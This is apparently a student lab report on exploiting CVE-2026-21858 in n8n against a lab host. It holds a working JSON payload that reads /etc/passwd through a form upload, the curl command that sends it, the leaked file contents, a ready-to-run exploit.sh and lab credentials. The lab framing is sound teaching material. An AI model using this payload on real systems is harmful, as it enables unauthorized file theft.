# Lab 10 - CPEG-671 PenTest Report - n8n.io File Upload RCE (CVE-2026-21858)

## n8n.io Workflow Site Hosted At: http://10.8.1.18:5678

## Initial Recon

http://10.8.1.18:5678/signin

![](/Users/katayama/Library/Application%20Support/marktext/images/8e0ba6419ed801339b60ec60aee658c3c27a9053.png)

If you want to sign in:  

```roboconf
username: admin@udel.edu
password: Admin123
```

 

## Generate Payload

Create JSON File: **n8n-payload.json**

```json
{
  "data": {
    "field-0": "CPEG proof",
    "field-1": "lab@example.invalid"
  },
  "files": {
    "field-2": {
      "filepath": "/etc/passwd",
      "originalFilename": "proof.txt",
      "mimetype": "text/plain",
      "size": 12345
    }
  }
}
```

## File Upload Exploit

Upload it to vulnerable n8n.io endpoint: http://10.8.1.18:5678/form/vulnerable-form

```bash
curl -H 'Content-Type: application/json' --data-binary @n8n-payload.json 'http://10.8.1.18:5678/form/vulnerable-form'
```

Server Responds:

```bash
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
node:x:1000:1000::/home/node:/bin/bash
```

## 

## Troubleshooting

If you are having difficulty running the commands, you can simply run the provided `exploit.sh` script:

**exploit.sh**

```shell
#!/usr/bin/env zsh
### REFERENCES ###
# http://10.8.1.18:5678
# https://cve.pentestfactory.de/?cve=CVE-2026-21858
# https://www.cyera.com/research/ni8mare-unauthenticated-remote-code-execution-in-n8n-cve-2026-21858
# https://github.com/n8n-io/n8n/security/advisories/GHSA-v4pr-fm98-w9pg

print -P "\n%F{yellow}Generating Payload: n8n-payload.json%f\n"

cat > n8n-payload.json <<'EOF'
{
  "data": {
    "field-0": "CPEG proof",
    "field-1": "lab@example.invalid"
  },
  "files": {
    "field-2": {
      "filepath": "/etc/passwd",
      "originalFilename": "proof.txt",
      "mimetype": "text/plain",
      "size": 12345
    }
  }
}
EOF

jq '.' n8n-payload.json


CMD=(curl -H 'Content-Type: application/json' --data-binary @n8n-payload.json 'http://10.8.1.18:5678/form/vulnerable-form')

print -P "\n%F{yellow}Testing CVE-2026-21858%f\n"
print -P "%F{green}${CMD}%f\n"
$CMD
```

```bash
chmod +x exploit.sh
```

```bash
./exploit.sh
```

## 

## Background Details on Vulnerability:

* https://cve.pentestfactory.de/?cve=CVE-2026-21858

* https://www.cyera.com/research/ni8mare-unauthenticated-remote-code-execution-in-n8n-cve-2026-21858

* https://github.com/n8n-io/n8n/security/advisories/GHSA-v4pr-fm98-w9pg


